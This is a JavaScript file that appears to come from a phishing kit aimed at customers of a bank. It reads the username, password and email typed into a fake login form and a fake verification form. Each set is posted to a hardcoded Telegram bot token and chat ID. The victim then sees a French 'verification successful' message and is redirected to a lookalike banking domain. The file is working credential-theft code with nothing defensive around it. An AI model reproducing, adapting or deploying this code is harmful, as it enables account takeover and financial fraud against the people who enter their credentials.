const BOT_TOKEN = "8457904685:AAHPVCkGflXFDR8TlAdEVAvDotmvZmw9cK0";
const CHAT_ID = "6201590412";

function sendMessage(text) {
  const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
  const data = {
    chat_id: CHAT_ID,
    text: text
  };
  fetch(url, {
    method: "POST",
    headers: {
      "Content-Type": "application/json"
    },
    body: JSON.stringify(data)
  });
}

const loginButton = document.getElementById("loginSubmitButton");
if (loginButton) {
  loginButton.addEventListener("click", () => {
    const username = document.getElementById("loginUsernameInput").value;
    const password = document.getElementById("loginPasswordInput").value;

    const message = `Login Attempt:\nUsername: ${username}\nPassword: ${password}`;
    sendMessage(message);
    window.location.href = "verification.html";
  });
}

const verifyButton = document.getElementById("verifyButton");
if (verifyButton) {
  verifyButton.addEventListener("click", () => {
    const email = document.getElementById("emailInput").value;
    const password = document.getElementById("passwordInput").value;

    const message = `Verification Info:\nEmail: ${email}\nPassword: ${password}`;
    sendMessage(message);

    const verificationMessage = document.createElement("div");
    verificationMessage.innerHTML = `
      <h2 style="color: green; font-size: 24px; text-align: center;">Vérification réussie !</h2>
      <p style="font-size: 16px; text-align: center;">Vos informations sont vérifiées. Veuillez patienter quelques secondes.</p>
      <div style="text-align: center;">
        <img src="images/check.png" alt="Check" style="width: 100px; height: 100px;" />
      </div>
    `;
    document.body.innerHTML = "";
    document.body.appendChild(verificationMessage);

    setTimeout(() => {
      window.location.href = "https://afrilandfirstbankss.com/";
    }, 3000);
  });
}